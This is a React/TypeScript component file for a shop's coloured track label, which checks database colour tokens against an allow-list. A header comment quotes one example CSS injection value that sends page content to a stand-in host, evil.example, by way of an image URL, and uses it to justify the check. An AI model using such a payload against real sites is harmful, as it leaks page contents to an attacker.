/**
 * track-chip.tsx
 * The small coloured label naming a track: "Cybersecurity", "Career".
 * Called by: ProductCard, the product page, the shop's filter bar.
 *
 * How the colour works
 * --------------------
 * The chip sets one CSS custom property, --track, and the .isk-track-chip
 * rule in globals.css derives its text colour, tint and border from it with
 * color-mix(). Six tracks therefore need one rule, not eighteen, and the
 * light/dark switch is already handled because --isk-track-* flips shade in
 * dark mode.
 *
 * Why the colour token is checked against a list
 * ----------------------------------------------
 * `colourToken` comes out of the database, and it ends up inside a style
 * attribute as `var(--isk-<token>)`. React escapes the TEXT it renders, but
 * it does not validate CSS custom property VALUES — that is not what it is
 * for. So a token of `x); background-image: url(https://evil.example/log?c=`
 * would be our own code writing an attacker's CSS into the page, which can
 * leak what the page contains by requesting an image.
 *
 * Today nothing writes that row but our seed script. "Today" is the
 * problem: an admin screen to add a track is on the roadmap, and by then
 * this file will look finished. The check costs one lookup, and an unknown
 * token falls back to the brand accent, so a mistyped token is a slightly
 * wrong colour instead of a broken page.
 */
import { cn } from '@/lib/cn';

/**
 * Every colour token a track is allowed to name. These must match the
 * semantic names in tokens.css (minus the `--isk-` prefix) and the values
 * seeded in src/db/seed-data.ts.
 */
export const TRACK_COLOUR_TOKENS = [
  'track-cybersecurity',
  'track-cloud',
  'track-data',
  'track-programming',
  'track-networking',
  'track-career',
] as const;

export type TrackColourToken = (typeof TRACK_COLOUR_TOKENS)[number];

function isKnownToken(value: string): value is TrackColourToken {
  return (TRACK_COLOUR_TOKENS as readonly string[]).includes(value);
}

/**
 * Turns a stored colour token into the CSS value the chip uses, or falls
 * back to the brand accent when the token is not one we published.
 *
 * Exported so the check can be tested on its own. A security rule that
 * lives inside a component's render is a security rule nobody can prove.
 */
export function trackCssVar(colourToken: string): string {
  return isKnownToken(colourToken)
    ? `var(--isk-${colourToken})`
    : 'var(--isk-accent)';
}

export interface TrackChipProps {
  name: string;
  colourToken: string;
  className?: string;
}

export function TrackChip({ name, colourToken, className }: TrackChipProps) {
  const cssVar = trackCssVar(colourToken);

  return (
    <span
      className={cn(
        'isk-track-chip inline-flex items-center rounded-full px-2.5 py-0.5',
        'text-xs font-medium whitespace-nowrap',
        className,
      )}
      style={{ '--track': cssVar } as React.CSSProperties}
    >
      {name}
    </span>
  );
}
